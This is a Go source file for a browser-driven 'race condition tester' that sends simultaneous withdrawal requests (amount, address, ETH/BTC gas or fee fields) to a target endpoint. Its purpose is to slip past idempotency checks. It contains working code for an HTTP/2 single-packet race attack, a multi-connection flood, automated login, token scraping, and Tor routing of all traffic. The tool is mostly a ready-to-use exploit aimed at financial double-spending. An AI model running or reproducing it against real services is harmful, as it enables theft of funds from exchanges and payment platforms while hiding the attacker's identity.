//go:build windows || darwin || linux
// +build windows darwin linux

// race_web.go – Race condition tester with browser‑based GUI.
// Run: go build -o race_web.exe race_web.go && .\race_web.exe
// Then open http://localhost:8080 in your browser.

package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"embed"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
	"golang.org/x/net/proxy"
)

// ----------------------------------------------------------------------------
// Embedded web UI (HTML, CSS, JS)
// ----------------------------------------------------------------------------
//
//go:embed index.html
var uiHTML embed.FS

// ----------------------------------------------------------------------------
// Global state for web API
// ----------------------------------------------------------------------------
var (
	mu           sync.Mutex
	running      bool
	lastResult   interface{}
	lastLog      []string
	globalDialer *sharedTorDialer
)

// ----------------------------------------------------------------------------
// Shared Tor dialer (single circuit)
// ----------------------------------------------------------------------------
type sharedTorDialer struct {
	proxyDialer proxy.ContextDialer
	mu          sync.Mutex
	activeConns []net.Conn
}

func newSharedTorDialer() (*sharedTorDialer, error) {
	dialer, err := proxy.SOCKS5("tcp", "127.0.0.1:9050", nil, proxy.Direct)
	if err != nil {
		return nil, err
	}
	return &sharedTorDialer{proxyDialer: dialer.(proxy.ContextDialer)}, nil
}

func (d *sharedTorDialer) DialContext(ctx context.Context, network, addr string) (net.Conn, error) {
	d.mu.Lock()
	defer d.mu.Unlock()
	conn, err := d.proxyDialer.DialContext(ctx, network, addr)
	if err == nil {
		if tcp, ok := conn.(*net.TCPConn); ok {
			tcp.SetNoDelay(true)
		}
		d.activeConns = append(d.activeConns, conn)
	}
	return conn, err
}

func (d *sharedTorDialer) CloseAll() {
	d.mu.Lock()
	defer d.mu.Unlock()
	for _, c := range d.activeConns {
		c.Close()
	}
	d.activeConns = nil
}

// ----------------------------------------------------------------------------
// Logging for web UI
// ----------------------------------------------------------------------------
func addLog(msg string) {
	mu.Lock()
	defer mu.Unlock()
	lastLog = append(lastLog, fmt.Sprintf("[%s] %s", time.Now().Format("15:04:05"), msg))
	if len(lastLog) > 100 {
		lastLog = lastLog[len(lastLog)-100:]
	}
}

// ----------------------------------------------------------------------------
// Payload building (with token override)
// ----------------------------------------------------------------------------
func buildPayload(amount float64, address, currency, idempotencyField string, gasLimit int64, gasPrice, feeRate, idempKey, tokenOverride string) ([]byte, error) {
	actualKey := idempKey
	if tokenOverride != "" {
		actualKey = tokenOverride
	}
	var payload map[string]interface{}
	switch currency {
	case "ETH":
		payload = map[string]interface{}{
			"amount":         amount,
			"address":        address,
			idempotencyField: actualKey,
			"gasLimit":       gasLimit,
			"gasPrice":       gasPrice,
			"currency":       "ETH",
		}
	case "BTC":
		payload = map[string]interface{}{
			"amount":         amount,
			"address":        address,
			idempotencyField: actualKey,
			"feeRate":        feeRate,
			"currency":       "BTC",
		}
	default:
		payload = map[string]interface{}{
			"amount":         amount,
			"address":        address,
			idempotencyField: actualKey,
		}
	}
	return json.Marshal(payload)
}

// ----------------------------------------------------------------------------
// HTTP/2 helpers
// ----------------------------------------------------------------------------
func randomString(n int) string {
	const letters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, n)
	for i := range b {
		b[i] = letters[rand.Intn(len(letters))]
	}
	return string(b)
}

func encodeHeaders(headers map[string]string) []byte {
	var buf bytes.Buffer
	enc := hpack.NewEncoder(&buf)
	for k, v := range headers {
		enc.WriteField(hpack.HeaderField{Name: k, Value: v})
	}
	return buf.Bytes()
}

func writeHeaders(conn net.Conn, framer *http2.Framer, streamID uint32, headers []byte, endStream bool) error {
	flags := http2.FlagHeadersEndHeaders
	if endStream {
		flags |= http2.FlagHeadersEndStream
	}
	return framer.WriteHeaders(http2.HeadersFrameParam{
		StreamID:      streamID,
		BlockFragment: headers,
		EndHeaders:    true,
		EndStream:     endStream,
	})
}

// ----------------------------------------------------------------------------
// Single‑packet attack (HTTP/2)
// ----------------------------------------------------------------------------
type attackResult struct {
	StreamID     uint32 `json:"stream_id"`
	StatusCode   int    `json:"status_code"`
	Body         string `json:"body,omitempty"`
	Success      bool   `json:"success"`
	AsyncPending bool   `json:"async_pending"`
	Err          string `json:"error,omitempty"`
}

func runSinglePacketAttack(params map[string]interface{}) ([]attackResult, error) {
	targetURL := params["url"].(string)
	cookie := params["cookie"].(string)
	amount := params["amount"].(float64)
	address := params["address"].(string)
	currency := params["currency"].(string)
	idempotencyField := params["idempotencyField"].(string)
	gasLimit := int64(params["gasLimit"].(float64))
	gasPrice := params["gasPrice"].(string)
	feeRate := params["feeRate"].(string)
	concurrency := int(params["concurrency"].(float64))
	timeoutSec := int(params["timeoutSec"].(float64))
	h2c := params["h2c"].(bool)
	insecure := params["insecure"].(bool)
	tokenPoolRaw, _ := params["tokenPool"].([]interface{})
	tokenPool := make([]string, len(tokenPoolRaw))
	for i, t := range tokenPoolRaw {
		tokenPool[i] = t.(string)
	}

	parsed, _ := url.Parse(targetURL)
	path := parsed.Path
	if path == "" {
		path = "/"
	}
	scheme := parsed.Scheme
	if h2c {
		scheme = "http"
	}
	authority := parsed.Host
	port := parsed.Port()
	if port == "" {
		if parsed.Scheme == "https" || (!h2c && parsed.Scheme != "http") {
			port = "443"
		} else {
			port = "80"
		}
	}
	addr := net.JoinHostPort(parsed.Hostname(), port)

	// Establish connection
	conn, err := globalDialer.DialContext(context.Background(), "tcp", addr)
	if err != nil {
		return nil, fmt.Errorf("dial: %w", err)
	}
	defer conn.Close()
	var finalConn net.Conn = conn
	if !h2c {
		tlsConf := &tls.Config{ServerName: parsed.Hostname(), InsecureSkipVerify: insecure, NextProtos: []string{"h2"}}
		tlsConn := tls.Client(conn, tlsConf)
		if err := tlsConn.Handshake(); err != nil {
			return nil, fmt.Errorf("TLS handshake: %w", err)
		}
		finalConn = tlsConn
	}
	// HTTP/2 preface
	preface := []byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
	if _, err := finalConn.Write(preface); err != nil {
		return nil, fmt.Errorf("preface: %w", err)
	}
	framer := http2.NewFramer(finalConn, finalConn)
	if err := framer.WriteSettings(); err != nil {
		return nil, fmt.Errorf("settings: %w", err)
	}
	finalConn.SetReadDeadline(time.Now().Add(5 * time.Second))
	framer.ReadFrame()
	finalConn.SetReadDeadline(time.Time{})

	// Prepare streams
	type stream struct {
		id       uint32
		headers  []byte
		body     []byte
		idempKey string
	}
	streams := make([]stream, concurrency)
	for i := 0; i < concurrency; i++ {
		streamID := uint32(1 + 2*i)
		idempKey := fmt.Sprintf("burst_%d_%s_%d", time.Now().UnixNano(), randomString(12), i)
		token := ""
		if i < len(tokenPool) {
			token = tokenPool[i]
		}
		bodyBytes, err := buildPayload(amount, address, currency, idempotencyField, gasLimit, gasPrice, feeRate, idempKey, token)
		if err != nil {
			return nil, fmt.Errorf("payload error: %w", err)
		}
		headers := map[string]string{
			":method":        "POST",
			":scheme":        scheme,
			":authority":     authority,
			":path":          path,
			"content-type":   "application/json",
			"content-length": fmt.Sprintf("%d", len(bodyBytes)),
		}
		if cookie != "" {
			headers["cookie"] = cookie
		}
		headerBlock := encodeHeaders(headers)
		streams[i] = stream{
			id:       streamID,
			headers:  headerBlock,
			body:     bodyBytes,
			idempKey: idempKey,
		}
	}
	// Write HEADERS
	for _, s := range streams {
		if err := writeHeaders(finalConn, framer, s.id, s.headers, false); err != nil {
			return nil, fmt.Errorf("write headers: %w", err)
		}
	}
	// Combine DATA frames
	var combinedData bytes.Buffer
	for _, s := range streams {
		flags := byte(http2.FlagDataEndStream)
		length := len(s.body)
		frame := make([]byte, 0, 9+length)
		frame = append(frame, byte(length>>16), byte(length>>8), byte(length))
		frame = append(frame, 0x00)
		frame = append(frame, flags)
		frame = append(frame, byte(s.id>>24), byte(s.id>>16), byte(s.id>>8), byte(s.id))
		frame = append(frame, s.body...)
		combinedData.Write(frame)
	}
	if _, err := finalConn.Write(combinedData.Bytes()); err != nil {
		return nil, fmt.Errorf("write DATA: %w", err)
	}

	// Read responses
	streamMap := make(map[uint32]int)
	for i, s := range streams {
		streamMap[s.id] = i
	}
	results := make([]attackResult, concurrency)
	type partial struct {
		statusCode int
		body       string
		ended      bool
		err        string
	}
	partials := make([]partial, concurrency)
	remaining := concurrency
	finalConn.SetReadDeadline(time.Now().Add(time.Duration(timeoutSec) * time.Second))
	for remaining > 0 {
		frame, err := framer.ReadFrame()
		if err != nil {
			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				addLog(fmt.Sprintf("Read timeout, %d streams incomplete", remaining))
			} else {
				addLog(fmt.Sprintf("Frame read error: %v", err))
			}
			break
		}
		switch f := frame.(type) {
		case *http2.HeadersFrame:
			idx, ok := streamMap[f.StreamID]
			if !ok {
				continue
			}
			decoder := hpack.NewDecoder(4096, nil)
			hf, _ := decoder.DecodeFull(f.HeaderBlockFragment())
			for _, h := range hf {
				if h.Name == ":status" {
					partials[idx].statusCode, _ = strconv.Atoi(h.Value)
				}
			}
			if f.StreamEnded() {
				partials[idx].ended = true
				remaining--
			}
		case *http2.DataFrame:
			idx, ok := streamMap[f.StreamID]
			if !ok {
				continue
			}
			partials[idx].body += string(f.Data())
			if f.StreamEnded() {
				partials[idx].ended = true
				remaining--
			}
		case *http2.RSTStreamFrame:
			idx, ok := streamMap[f.StreamID]
			if ok {
				partials[idx].err = fmt.Sprintf("RST_STREAM: %v", f.ErrCode)
				partials[idx].ended = true
				remaining--
			}
		}
	}
	for i := range streams {
		res := attackResult{
			StreamID:   streams[i].id,
			StatusCode: partials[i].statusCode,
			Body:       partials[i].body,
			Err:        partials[i].err,
		}
		lowerBody := strings.ToLower(res.Body)
		res.Success = (res.StatusCode >= 200 && res.StatusCode < 300) &&
			!strings.Contains(lowerBody, "error") &&
			!strings.Contains(lowerBody, "duplicate") &&
			!strings.Contains(lowerBody, "too many requests")
		if res.Success && (strings.Contains(lowerBody, "pending") || strings.Contains(lowerBody, "queued")) {
			res.AsyncPending = true
		}
		results[i] = res
	}
	return results, nil
}

// ----------------------------------------------------------------------------
// Flood attack (many TCP connections)
// ----------------------------------------------------------------------------
type floodResult struct {
	Index      int    `json:"index"`
	StatusCode int    `json:"status_code"`
	Body       string `json:"body,omitempty"`
	Success    bool   `json:"success"`
	Error      string `json:"error,omitempty"`
	Duration   string `json:"duration"`
}

func runFloodAttack(params map[string]interface{}) ([]floodResult, error) {
	targetURL := params["url"].(string)
	cookie := params["cookie"].(string)
	amount := params["amount"].(float64)
	address := params["address"].(string)
	currency := params["currency"].(string)
	idempotencyField := params["idempotencyField"].(string)
	gasLimit := int64(params["gasLimit"].(float64))
	gasPrice := params["gasPrice"].(string)
	feeRate := params["feeRate"].(string)
	concurrency := int(params["concurrency"].(float64))
	h2c := params["h2c"].(bool)
	insecure := params["insecure"].(bool)
	tokenPoolRaw, _ := params["tokenPool"].([]interface{})
	tokenPool := make([]string, len(tokenPoolRaw))
	for i, t := range tokenPoolRaw {
		tokenPool[i] = t.(string)
	}

	parsed, _ := url.Parse(targetURL)
	host := parsed.Hostname()
	port := parsed.Port()
	if port == "" {
		if parsed.Scheme == "https" || (!h2c && parsed.Scheme != "http") {
			port = "443"
		} else {
			port = "80"
		}
	}
	useTLS := (parsed.Scheme == "https") || (!h2c && parsed.Scheme != "http")
	results := make([]floodResult, concurrency)
	var wg sync.WaitGroup
	startChan := make(chan struct{})

	for i := 0; i < concurrency; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			<-startChan
			start := time.Now()
			addr := net.JoinHostPort(host, port)
			conn, err := globalDialer.DialContext(context.Background(), "tcp", addr)
			if err != nil {
				results[idx] = floodResult{Index: idx, Error: err.Error(), Duration: time.Since(start).String()}
				return
			}
			defer conn.Close()

			var finalConn net.Conn = conn
			if useTLS {
				tlsConf := &tls.Config{ServerName: host, InsecureSkipVerify: insecure}
				tlsConn := tls.Client(conn, tlsConf)
				if err := tlsConn.Handshake(); err != nil {
					results[idx] = floodResult{Index: idx, Error: err.Error(), Duration: time.Since(start).String()}
					return
				}
				finalConn = tlsConn
			}

			path := parsed.Path
			if path == "" {
				path = "/"
			}
			idempKey := fmt.Sprintf("flood_%d_%s_%d", time.Now().UnixNano(), randomString(12), idx)
			token := ""
			if idx < len(tokenPool) {
				token = tokenPool[idx]
			}
			bodyBytes, err := buildPayload(amount, address, currency, idempotencyField, gasLimit, gasPrice, feeRate, idempKey, token)
			if err != nil {
				results[idx] = floodResult{Index: idx, Error: err.Error(), Duration: time.Since(start).String()}
				return
			}
			req, err := http.NewRequest("POST", targetURL, bytes.NewReader(bodyBytes))
			if err != nil {
				results[idx] = floodResult{Index: idx, Error: err.Error(), Duration: time.Since(start).String()}
				return
			}
			req.Header.Set("Content-Type", "application/json")
			if cookie != "" {
				req.Header.Set("Cookie", cookie)
			}
			if err := req.Write(finalConn); err != nil {
				results[idx] = floodResult{Index: idx, Error: err.Error(), Duration: time.Since(start).String()}
				return
			}
			resp, err := http.ReadResponse(bufio.NewReader(finalConn), req)
			if err != nil {
				results[idx] = floodResult{Index: idx, Error: err.Error(), Duration: time.Since(start).String()}
				return
			}
			defer resp.Body.Close()
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
			success := (resp.StatusCode >= 200 && resp.StatusCode < 300) &&
				!strings.Contains(strings.ToLower(string(body)), "error") &&
				!strings.Contains(strings.ToLower(string(body)), "duplicate")
			results[idx] = floodResult{
				Index:      idx,
				StatusCode: resp.StatusCode,
				Body:       string(body),
				Success:    success,
				Duration:   time.Since(start).String(),
			}
		}(i)
	}
	close(startChan)
	wg.Wait()
	return results, nil
}

// ----------------------------------------------------------------------------
// Probe (single request)
// ----------------------------------------------------------------------------
func runProbe(params map[string]interface{}) (int, string, error) {
	targetURL := params["url"].(string)
	cookie := params["cookie"].(string)
	amount := params["amount"].(float64)
	address := params["address"].(string)
	currency := params["currency"].(string)
	idempotencyField := params["idempotencyField"].(string)
	gasLimit := int64(params["gasLimit"].(float64))
	gasPrice := params["gasPrice"].(string)
	feeRate := params["feeRate"].(string)
	h2c := params["h2c"].(bool)
	insecure := params["insecure"].(bool)

	parsed, _ := url.Parse(targetURL)
	host := parsed.Hostname()
	port := parsed.Port()
	if port == "" {
		if parsed.Scheme == "https" || (!h2c && parsed.Scheme != "http") {
			port = "443"
		} else {
			port = "80"
		}
	}
	addr := net.JoinHostPort(host, port)
	conn, err := globalDialer.DialContext(context.Background(), "tcp", addr)
	if err != nil {
		return 0, "", fmt.Errorf("dial: %w", err)
	}
	defer conn.Close()
	var finalConn net.Conn = conn
	if !h2c {
		tlsConf := &tls.Config{ServerName: host, InsecureSkipVerify: insecure, NextProtos: []string{"h2"}}
		tlsConn := tls.Client(conn, tlsConf)
		if err := tlsConn.Handshake(); err != nil {
			return 0, "", fmt.Errorf("TLS: %w", err)
		}
		finalConn = tlsConn
	}
	// HTTP/2 preface
	preface := []byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
	if _, err := finalConn.Write(preface); err != nil {
		return 0, "", fmt.Errorf("preface: %w", err)
	}
	framer := http2.NewFramer(finalConn, finalConn)
	if err := framer.WriteSettings(); err != nil {
		return 0, "", fmt.Errorf("settings: %w", err)
	}
	finalConn.SetReadDeadline(time.Now().Add(5 * time.Second))
	framer.ReadFrame()
	finalConn.SetReadDeadline(time.Time{})

	path := parsed.Path
	if path == "" {
		path = "/"
	}
	scheme := parsed.Scheme
	if h2c {
		scheme = "http"
	}
	idempKey := "probe_" + randomString(16)
	bodyBytes, err := buildPayload(amount, address, currency, idempotencyField, gasLimit, gasPrice, feeRate, idempKey, "")
	if err != nil {
		return 0, "", err
	}
	headers := map[string]string{
		":method":        "POST",
		":scheme":        scheme,
		":authority":     parsed.Host,
		":path":          path,
		"content-type":   "application/json",
		"content-length": fmt.Sprintf("%d", len(bodyBytes)),
	}
	if cookie != "" {
		headers["cookie"] = cookie
	}
	headerBlock := encodeHeaders(headers)
	streamID := uint32(1)
	if err := writeHeaders(finalConn, framer, streamID, headerBlock, false); err != nil {
		return 0, "", fmt.Errorf("write headers: %w", err)
	}
	if err := framer.WriteData(streamID, true, bodyBytes); err != nil {
		return 0, "", fmt.Errorf("write data: %w", err)
	}
	var statusCode int
	var respBody bytes.Buffer
	for {
		frame, err := framer.ReadFrame()
		if err != nil {
			return 0, "", fmt.Errorf("read response: %w", err)
		}
		switch f := frame.(type) {
		case *http2.HeadersFrame:
			if f.StreamID != streamID {
				continue
			}
			decoder := hpack.NewDecoder(4096, nil)
			hf, _ := decoder.DecodeFull(f.HeaderBlockFragment())
			for _, h := range hf {
				if h.Name == ":status" {
					statusCode, _ = strconv.Atoi(h.Value)
				}
			}
			if f.StreamEnded() {
				goto done
			}
		case *http2.DataFrame:
			if f.StreamID != streamID {
				continue
			}
			respBody.Write(f.Data())
			if f.StreamEnded() {
				goto done
			}
		}
	}
done:
	return statusCode, respBody.String(), nil
}

// ----------------------------------------------------------------------------
// Auto‑login and token helpers (for web)
// ----------------------------------------------------------------------------
func webAutoLogin(loginURL, username, password string, insecure bool) (string, error) {
	dialer, _ := proxy.SOCKS5("tcp", "127.0.0.1:9050", nil, proxy.Direct)
	transport := &http.Transport{
		DialContext:     dialer.(proxy.ContextDialer).DialContext,
		TLSClientConfig: &tls.Config{InsecureSkipVerify: insecure},
	}
	jar, err := cookiejar.New(nil)
	if err != nil {
		return "", err
	}
	client := &http.Client{Transport: transport, Jar: jar}
	data := url.Values{}
	data.Set("username", username)
	data.Set("password", password)
	req, err := http.NewRequest("POST", loginURL, strings.NewReader(data.Encode()))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK && resp.StatusCode != http.StatusFound {
		return "", fmt.Errorf("login failed with status %d", resp.StatusCode)
	}
	var cookieStr string
	for _, c := range client.Jar.Cookies(req.URL) {
		cookieStr += c.Name + "=" + c.Value + "; "
	}
	return strings.TrimSuffix(cookieStr, "; "), nil
}

func webFetchToken(targetURL, cookie, idempotencyField string, insecure bool) (string, error) {
	parsed, _ := url.Parse(targetURL)
	pageURL := fmt.Sprintf("%s://%s/", parsed.Scheme, parsed.Host)
	dialer, _ := proxy.SOCKS5("tcp", "127.0.0.1:9050", nil, proxy.Direct)
	transport := &http.Transport{
		DialContext:     dialer.(proxy.ContextDialer).DialContext,
		TLSClientConfig: &tls.Config{InsecureSkipVerify: insecure},
	}
	jar, err := cookiejar.New(nil)
	if err != nil {
		return "", err
	}
	client := &http.Client{Transport: transport, Jar: jar}
	req, err := http.NewRequest("GET", pageURL, nil)
	if err != nil {
		return "", err
	}
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", err
	}
	patterns := []string{
		`name=["']` + idempotencyField + `["']\s+value=["']([^"']+)["']`,
		`"` + idempotencyField + `"\s*:\s*"([^"]+)"`,
	}
	for _, pat := range patterns {
		re := regexp.MustCompile(pat)
		if match := re.FindSubmatch(body); len(match) > 1 {
			return string(match[1]), nil
		}
	}
	return "", fmt.Errorf("token not found")
}

// ----------------------------------------------------------------------------
// HTTP API handlers
// ----------------------------------------------------------------------------
func handleStatus(w http.ResponseWriter, r *http.Request) {
	mu.Lock()
	defer mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{
		"running": running,
		"logs":    lastLog,
	})
}

func handleProbe(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "POST only", http.StatusMethodNotAllowed)
		return
	}
	mu.Lock()
	if running {
		mu.Unlock()
		http.Error(w, "Attack already running", http.StatusConflict)
		return
	}
	running = true
	mu.Unlock()
	defer func() {
		mu.Lock()
		running = false
		mu.Unlock()
	}()

	var params map[string]interface{}
	if err := json.NewDecoder(r.Body).Decode(&params); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	addLog("Starting probe...")
	status, body, err := runProbe(params)
	if err != nil {
		addLog(fmt.Sprintf("Probe error: %v", err))
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	addLog(fmt.Sprintf("Probe completed – HTTP %d", status))
	mu.Lock()
	lastResult = map[string]interface{}{
		"type":   "probe",
		"status": status,
		"body":   body,
	}
	mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{
		"status": status,
		"body":   body,
	})
}

func handleAttack(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "POST only", http.StatusMethodNotAllowed)
		return
	}
	mu.Lock()
	if running {
		mu.Unlock()
		http.Error(w, "Attack already running", http.StatusConflict)
		return
	}
	running = true
	mu.Unlock()
	defer func() {
		mu.Lock()
		running = false
		mu.Unlock()
	}()

	var params map[string]interface{}
	if err := json.NewDecoder(r.Body).Decode(&params); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	mode := params["mode"].(string)
	addLog(fmt.Sprintf("Starting %s attack with concurrency %v", mode, params["concurrency"]))
	var result interface{}
	var err error
	if mode == "single" {
		result, err = runSinglePacketAttack(params)
	} else {
		result, err = runFloodAttack(params)
	}
	if err != nil {
		addLog(fmt.Sprintf("Attack error: %v", err))
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	// Count successes
	var successCount int
	switch v := result.(type) {
	case []attackResult:
		for _, r := range v {
			if r.Success {
				successCount++
			}
		}
	case []floodResult:
		for _, r := range v {
			if r.Success {
				successCount++
			}
		}
	}
	addLog(fmt.Sprintf("Attack completed – %d successes", successCount))
	mu.Lock()
	lastResult = result
	mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(result)
}

func handleLogin(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "POST only", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		LoginURL string `json:"loginUrl"`
		Username string `json:"username"`
		Password string `json:"password"`
		Insecure bool   `json:"insecure"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	cookie, err := webAutoLogin(req.LoginURL, req.Username, req.Password, req.Insecure)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"cookie": cookie})
}

func handleFetchToken(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "POST only", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TargetURL        string `json:"targetUrl"`
		Cookie           string `json:"cookie"`
		IdempotencyField string `json:"idempotencyField"`
		Insecure         bool   `json:"insecure"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	token, err := webFetchToken(req.TargetURL, req.Cookie, req.IdempotencyField, req.Insecure)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"token": token})
}

func handleLogs(w http.ResponseWriter, r *http.Request) {
	mu.Lock()
	defer mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(lastLog)
}

// ----------------------------------------------------------------------------
// Main – start web server
// ----------------------------------------------------------------------------
func main() {
	rand.Seed(time.Now().UnixNano())
	// Initialise shared Tor dialer
	var err error
	globalDialer, err = newSharedTorDialer()
	if err != nil {
		log.Fatalf("Failed to create Tor dialer: %v", err)
	}
	defer globalDialer.CloseAll()

	// Graceful shutdown
	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigChan
		log.Println("Shutting down...")
		globalDialer.CloseAll()
		os.Exit(0)
	}()

	// Serve embedded HTML UI
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		data, err := uiHTML.ReadFile("index.html")
		if err != nil {
			http.Error(w, "UI file missing", http.StatusInternalServerError)
			return
		}
		w.Header().Set("Content-Type", "text/html")
		w.Write(data)
	})
	http.HandleFunc("/api/status", handleStatus)
	http.HandleFunc("/api/probe", handleProbe)
	http.HandleFunc("/api/attack", handleAttack)
	http.HandleFunc("/api/login", handleLogin)
	http.HandleFunc("/api/fetch-token", handleFetchToken)
	http.HandleFunc("/api/logs", handleLogs)

	log.Println("Starting web server on http://localhost:8080")
	log.Println("Terminal: press Ctrl+C to stop")
	log.Fatal(http.ListenAndServe(":8080", nil))
}
